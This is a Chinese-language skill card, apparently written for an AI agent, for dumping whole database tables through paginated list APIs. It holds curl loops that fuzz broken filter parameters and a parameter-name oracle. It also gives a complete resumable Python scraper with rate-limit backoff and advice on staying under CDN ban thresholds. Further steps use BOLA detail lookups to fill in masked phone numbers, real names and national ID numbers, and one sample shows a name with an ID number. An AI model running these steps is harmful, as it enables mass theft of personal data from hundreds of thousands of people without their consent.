---
name: api-bulk-dump
aliases: ["列表接口全量拖下来", "翻页翻到底看total", "怎么确认数据全拖完了", "分页接口全表拖库", "pageSize调大能拉多少"]
description: >-
  列表接口全表拖库工序卡。触发：任何带 page / pageNum / offset / limit / pageSize / per_page 的 list 接口；
  接口正常只返回「我自己的」数据但带 total 字段；`level / type / status / cate_id / is_xx` 这类选择器参数
  传非法值后 total 暴涨；翻到某页开始 0 新增；或要回答「这是全部吗、多少条」。产出：一张落盘表
  （去重行数）+ 服务端声称数（total）+ 覆盖率证据（canary 双向自证）。
group: biz
chain_stage: ② 互联网资产权限·数据面
absorbed:
  - api-bulk-table-dump §2 枚举型过滤参数失效 / §2.5 id 必填但被忽略 / §2.6 参数名预言机
  - api-scope-bypass-mass-export §2 total oracle / §4 抓取工艺（并发与封禁）
version: 1.0.0
---

# 列表接口全表拖库（过滤失效 → 全量 → 真实条数）

## 一、触发信号

- 列表端点：`/list`、`/page`、`/query`、`/search`、`/rank`、`/feed`、`/members`、`/orders`，带 `page/pageNum/offset/limit/pageSize/per_page/cursor`，响应里有 `total / last_page / pageSize / current_page / count`。
- 正常数据是「我自己的」：`parent_id=me`、`user_id=me`、`tenant=me`，别人的看不到；选择器参数为 `level / type / status / scope / group / role / grade / cate_id / is_all / depth / node`。
- 把 `level=1` 改成 `level=0/99/-1/'abc'` 后 `total` 从几十跳到几十万。
- `id` 参数「必填但传了也不过滤」：不传回 `400 参数错误`，传任意值返回同一批行（自卷型 list）。

## 二、判据（三个数必须自洽）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `dump-confirmed` | 三向自洽 + 一条穿透证据：① 落盘**去重后**行数 == 服务端声称 `total`（或饱和曲线已压平）② 唯一主键数与行数一致 ③ **canary 双向**：自己第二个账号新注册的行出现在数据里（证明实时、跨账号可读、无结构性过滤）④ 抽查任意 3 条，字段可在另一接口独立复核 | 文件路径 + 去重行数 + total + canary 的 `uid/phone` + 3 条抽查值 |
| `dump-unverified` | `total` 暴涨且拿到了首页，但中间被 403/429 掐断、或翻页 0 新增、或只取到总数 <30% | 已落盘行数 / total / 断点位置，只进台账 |
| `dump-hint` | `total` 随参数变化但返回行仍是自己的；或首行 id 不属自己但字段全打码且无详情口 | 记 total 变化前后与首行样本 |
| `false-positive` | ① 前端本地分页（API 本来就返回全部，切片在前端——既非越权也非拖库）② 返回的是字典/城市/配置公共表（无自然人字段）③ 打码字段无任何明文回查路径且只有几百条 | 写明排除依据与数据性质 |

硬门槛：**报「全量」必须给分母**。`total` 是当前过滤条件下的计数，不是库总量；`total` 也常不等于可翻页上限（5 万行截断很常见）。分母必须能指出出自哪个字段/哪次查询。

## 三、命令

### 3.1 先拿一个能进 handler 的 token
```bash
# 路 1：自助注册（最快）。字段名用校验错误当预言机逐格补齐（「[邀请码]格式不正确」= 7 位数字）
curl -s -X POST 'https://<TARGET>/api/register' -H 'Content-Type: application/json' -d '{"phone":"<PHONE>"}' | jq -c '{code,msg,errors}'
# 路 2：客户端加密是纸糊的——去掉密文字段直传明文
curl -s -X POST 'https://<TARGET>/api/<MD5TS>.js' -H 'Content-Type: application/json' -d '{"c":"<C>","a":"<A>","t":"<TS>","token":"<TOKEN>"}' | head -c 300
# 路 3：登录头名核对（头名写错会让全端点 401，被误判成没权限）
curl -s -o /dev/null -w 'Authorization:%{http_code} ' 'https://<TARGET>/api/user/info' -H "Authorization: Bearer <TOKEN>"
curl -s -o /dev/null -w 'token:%{http_code}\n' 'https://<TARGET>/api/user/info' -H "token: <TOKEN>"
```

### 3.2 过滤失效放大（一跳到底）
```bash
U='https://<TARGET>/front-api/member/list'
curl -s "$U?level=1&page=1&limit=5" -H "Authorization: Bearer <TOKEN>" | jq -c '.data|{total,rows:((.list//.data)|length)}'
for v in 0 4 9 99 -1 '' abc '1,1' null '[]' all; do
  printf 'level=%-6s -> ' "$v"; curl -s "$U?level=$v&page=1&limit=5" -H "Authorization: Bearer <TOKEN>" \
    | jq -rc '{total:(.data.total//.total),first:((.data.list//.data)[0].id//"-")}' 2>/dev/null || echo err
done
curl -s "$U?level[]=1&page=1&limit=5" -H "Authorization: Bearer <TOKEN>" | jq -c '.data.total'   # 数组形态常丢掉 where
```
命中特征：`total` 变全站量级、`per_page` 被硬顶、首行 id 明显不是自己的下级。**判据是 total 与首行 id 双变**，只看 total 会被「参数忽略但默认范围没变」骗。

### 3.3 参数名预言机 + pageSize 上限（每接口单独试）
```bash
SENT='13800138000'    # 必然不存在的哨兵值：total 归零 = 参数真实生效（可当枚举器）；不变 = 被忽略
for p in phone mobile username realname id_card member_id user_id dept_id group_id; do
  printf '%-10s ' "$p"; curl -s "$U?$p=$SENT&page=1&limit=5" -H "Authorization: Bearer <TOKEN>" | jq -rc '.data.total'
done
for ep in member/list order/list points/log speech/like/record; do for s in 10 50 100 500 1000 5000; do
  printf '%-26s %-5s ' "$ep" "$s"; curl -s "https://<TARGET>/front-api/$ep?page=1&pageSize=$s" -H "Authorization: Bearer <TOKEN>" \
    | jq -rc '{n:((.data.list//.data.rows//.data)|length), total:(.data.total//.total)}' 2>/dev/null || echo err
done; done
```
同站里帖子表可能硬顶 10、点赞明细表却吃 500——上限决定遍历页数（`pages = total / cap`）。

### 3.4 全量遍历脚本（断点续跑 + 去重 + 退避）
```python
#!/usr/bin/env python3
# dump.py <url> —— 断点续跑 / 去重落盘 / 403 退避 / 连续 5 页 0 新增即停（到顶或被截断）
import json, os, sys, time, httpx
url, out, state, size, key = sys.argv[1], 'dump.jsonl', 'dump.state', 500, 'id'
H = {'Authorization': 'Bearer <TOKEN>', 'User-Agent': 'Mozilla/5.0'}
page = int(open(state).read()) if os.path.exists(state) else 1
seen = {str(json.loads(l)[key]) for l in open(out)} if os.path.exists(out) else set()
print(f'[resume] page={page} seen={len(seen)}')
def rows_of(js):
    d = js.get('data', js)
    for k in ('list', 'rows', 'items', 'records', 'data', 'content'):
        if isinstance(d.get(k), list): return d[k], d.get('total')
    return (d if isinstance(d, list) else []), (d.get('total') if isinstance(d, dict) else None)
c = httpx.Client(timeout=20, headers=H, follow_redirects=True); dry = 0
with open(out, 'a', encoding='utf-8') as w:
    while True:
        try: r = c.get(url, params={'page': page, 'pageSize': size, 'level': 0})
        except Exception as e: print('net', e); time.sleep(3); continue
        if r.status_code in (403, 429):
            b = int(r.headers.get('Retry-After', 60)); print(f'[{r.status_code}] sleep {b}s'); time.sleep(b); continue
        if r.status_code != 200: print('stop', r.status_code, r.text[:120]); break
        rows, total = rows_of(r.json())
        if not rows: print('stop empty page', page, 'total', total, 'got', len(seen)); break
        new = 0
        for x in rows:
            k = str(x.get(key))
            if k in seen: continue
            seen.add(k); new += 1; w.write(json.dumps(x, ensure_ascii=False) + '\n')
        w.flush(); open(state, 'w').write(str(page + 1))
        dry = dry + 1 if new == 0 else 0
        if page % 20 == 0 or new == 0: print(f'page={page} new={new} uniq={len(seen)} total={total}')
        if dry >= 5: print('flat uniq=%d total=%s' % (len(seen), total)); break
        page += 1; time.sleep(0.15)
print('DONE uniq=%d -> %s' % (len(seen), out))
```
```bash
python3 dump.py 'https://<TARGET>/front-api/member/list' &   # 后台跑，进度看日志
tail -3 dump.jsonl | jq -c '{id,phone}'
```
`level=0` 是打洞参数，按 §3.2 实测到的绕过值替换。

### 3.5 封禁水线（先找水线，别一上来 100 线程）
```bash
for c in 10 30 60; do echo "== concurrency $c"
  timeout 60 bash -c "seq 1 $((c*20)) | xargs -P $c -I{} curl -s -o /dev/null -w '%{http_code}\n' \
    'https://<TARGET>/front-api/member/list?page={}&limit=500' -H 'Authorization: Bearer <TOKEN>'" | sort | uniq -c
done
```
实测参考（中国 CDN 站）：100 线程 ≈ 128 条/秒 → 8 分钟后 nginx 403 封约 10 分钟；30 线程可长跑。把水线写进脚本的 `size`/并发，别用默认值硬冲。

### 3.6 真实条数与覆盖率（三数自洽 + canary 双向）
```bash
curl -s 'https://<TARGET>/front-api/member/list?page=1&limit=1' -H "Authorization: Bearer <TOKEN>" | jq -r '.data.total'   # ① 声称
jq -r '.id' dump.jsonl | sort -u | wc -l      # ② 去重后主键数（= 实体数，唯一口径）
wc -l < dump.jsonl                            # ③ 总行数：与②不等说明重试写重了
NEWID=$(curl -s 'https://<TARGET>/api/user/info' -H "Authorization: Bearer <NEW_TOKEN>" | jq -r '.data.id')
grep -c "\"$NEWID\"" dump.jsonl               # ④ canary 正例：刚注册的号必须在表里
# 随机排序接口（order by rand()）没有页码概念 → 用饱和曲线：唯一数连续两轮不增即到顶
for i in $(seq 1 60); do curl -s -X POST 'https://<TARGET>/api/index/newaddlist' -H 'Content-Type: application/json' \
  -d '{"page":1}' | jq -r '.data[]?.id'; done | sort -u | wc -l
```

### 补充：api-bulk-table-dump 的可执行细节

> 源卡 `hermes-skills/security/api-bulk-table-dump/SKILL.md`（36672 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**2. 核心杠杆：枚举型过滤参数失效（一跳到底）**

```bash
典型实现：
  if ($level == 1)      $q->where('parent_id', $me);
  elseif ($level == 2)  $q->where('parent_two_id', $me);
  // 没有 else，默认 $q 只是 Model::query()
正常：level=1..3 → 只返回自己下级
test：level=0    → 整张 members 表（本案 355,349 行，每行带完整手机号）
```

**3. 分页拖全量（并发 + 断点续跑）**

```python
# 关键点：
# 1) limit 先试到服务端上限（本案封顶 50，传 100 也只回 50）
# 2) ThreadPoolExecutor(8~40) 按页并发；每页 append 到 JSONL，state 文件记最后成功页
# 3) 403 自动重登换 token（Laravel 加密 token 约 10–20 分钟过期）
# 4) 结束时按主键 dedupe —— 并发+重试必然产生重复页（本案 355,650 行去重后 355,350）
```

**4. BOLA 回填敏感列（把脱敏表变实名库）**

```bash
GET/POST /Member/getMemberInfo?phone=139xxxxxxxx
→ {"realname":"王朝阳","id_number":"140825200703129512"}   # 完整姓名 + 身份证
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 全表落到 JSONL | 校验条数/字段完整性/去重 | `data-quality-verify` |
| 打码字段大量出现 | 找明文语料做 join，或找按号查详情接口 | `data-join-assembly` |
| 按 `phone/id` 查详情且不校验归属 | 逐号补全真名/证件 | `idor-bola` / 本卡 §3.3 枚举器 |
| 响应 `data` 是 base64 | 先解包络再回来遍历 | `response-decrypt-recover` |
| 后台有导出按钮 | 导出通道往往不受 dataScope 限制 | `admin-console-export` |
| 翻 2 万行就 0 新增而 `total` 更大 | 服务端分页截断，换 id 游标 / 时间分片 | 本卡 §3.4 改 `min_id` 增量 |

## 五、常见假阴性（最容易把「有洞」判成「没有」）

1. **信封路径错**：`{"status_code":200,"data":{"current_page":1,"total":49264,"data":[...]}}` —— 行在 `data.data`。按 `data.list`/`data.rows` 取会恒空而 `total` 正常。判据：**`total>0` 却取不到行 = 解析路径错，不是没权限**，先 `print(r.text[:400])`。
2. **部分表不带过滤参数就不回行**：不带 `status` 时回 `total=N` + `data:[]`，必须 `status=0/1/2` 各拉一遍再并集，否则只拿到三分之一。
3. **端点只认 PUT**：`GET` 回 `405 Supported methods: PUT` —— 按 `Allow` 头切方法，不要判端点不存在。
4. **`pageSize` 被静默硬顶**：传 1000 回 50，按 1000 算页数会漏 95%。判据：`len(rows)` 与传入值对比，用实际值算页数。
5. **`total` ≠ 可翻页上限**：关系表常 5 万行截断，`total=132,405` 但翻到 5 万就 0 新增。判据「连续 0 新增即到顶」，缺口写成「可翻页上限 N / 声称 M」，别当成漏拉。
6. **打码不等于拿不到**：全表行手机号打码，但同站往往有按 `phone/id` 查详情的接口（设计给「显示推荐人信息」用）不做归属校验——两跳 = 全量明文。别看到打码就判 `false-positive`。
7. **`ret=0` 陷阱**：`{"ret":0,"msg":"..."}` 在中文系统里常是**错误码**不是成功。判成功要看数据是否真落库。

## 六、清理与留痕

- 落盘统一到 `<RUN>/07-dump/<资源名>.jsonl` + `.state`（断点）+ `.meta.json`（`url / 参数原文 / total / 去重行数 / 抓取时段 / 并发水线`）。**meta 必须有参数原文**，否则别人无法复现同一份数据。
- 大文件先 `df -h /`；交付件 gzip 并写压缩前后行数。脚本一律前台或可 kill 的后台任务，收工 `pkill -f dump.py`。
- 别把 JSONL 提交进仓库或贴进聊天（本库只在本机）；导出给客户先字段裁剪（去掉 `password/hash/token` 列）。

## 七、与相邻卡的分工

本卡只管「把一张表从列表接口里完整拉下来，并证明拉全了」。拉完后的条数/字段/去重四项校验交 `data-quality-verify`；多接口拼装与遮罩还原交 `data-join-assembly`；后台导出通道交 `admin-console-export`；响应加密交 `response-decrypt-recover`。本卡不做利用、不做提权，只做数据获取与完整性自证。
